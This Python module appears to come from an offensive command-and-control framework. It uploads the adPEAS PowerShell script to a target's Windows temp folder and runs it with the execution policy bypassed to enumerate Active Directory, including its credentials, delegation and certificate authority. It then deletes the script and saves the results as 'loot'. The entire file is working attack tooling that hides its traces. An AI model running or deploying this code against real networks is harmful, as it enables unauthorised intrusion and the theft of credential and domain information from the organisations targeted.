"""
ADPeas Operation: Active Directory enumeration via ADPeas.ps1.

Uploads ADPeas.ps1 to target, executes with configurable modules,
captures output and stores as loot.
"""

from pathlib import Path

from .base import BaseOperation, save_loot_file
from .armory import get_script_path


async def run_adpeas(op_id: str, session_id: str, params: dict):
    op = BaseOperation(op_id, session_id, action_id=params.get("_action_id"))
    session = await op.get_session()

    adpeas_path = get_script_path("ADPeas")
    if not adpeas_path.exists():
        op.log("ADPeas.ps1 not found — set path in Settings > Scripts Directory", level="error")
        op.log("Download from: https://github.com/61106960/adPEAS", level="info")
        return

    modules = params.get("modules", "Domain,CA,Creds,Delegation,Accounts,Computer")
    remote_temp = r"C:\Windows\Temp\adp_tmp.ps1"

    try:
        op.log_cmd("upload", "ADPeas.ps1", dest=remote_temp)
        with open(adpeas_path, "rb") as f:
            await session.upload(remote_temp, f.read())

        ps_cmd = f". {remote_temp}; Invoke-ADPeas -Module {modules}"
        op.log_cmd("execute", "powershell.exe", ["-ExecutionPolicy", "Bypass", "-Command", ps_cmd])
        result = await session.execute(
            "powershell.exe",
            ["-ExecutionPolicy", "Bypass", "-Command", ps_cmd],
            output=True,
        )

        # Clean up
        op.log_cmd("rm", remote_temp)
        await session.rm(remote_temp)

        output = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""

        if output:
            local = save_loot_file(op.op_id, op.session_id, "adpeas_results.txt", output.encode())
            op.store_loot(
                "enumeration",
                "ADPeas Results",
                file_path=local,
                description=f"ADPeas AD enumeration (modules: {modules})",
                size_bytes=len(output),
            )
            op.log(f"ADPeas output collected ({len(output)} bytes)")
        else:
            op.log("ADPeas produced no stdout output", level="warn")

        if stderr:
            op.log(f"ADPeas stderr: {stderr[:500]}", level="warn")

    except Exception as e:
        op.log(f"ADPeas execution failed: {e}", level="error")
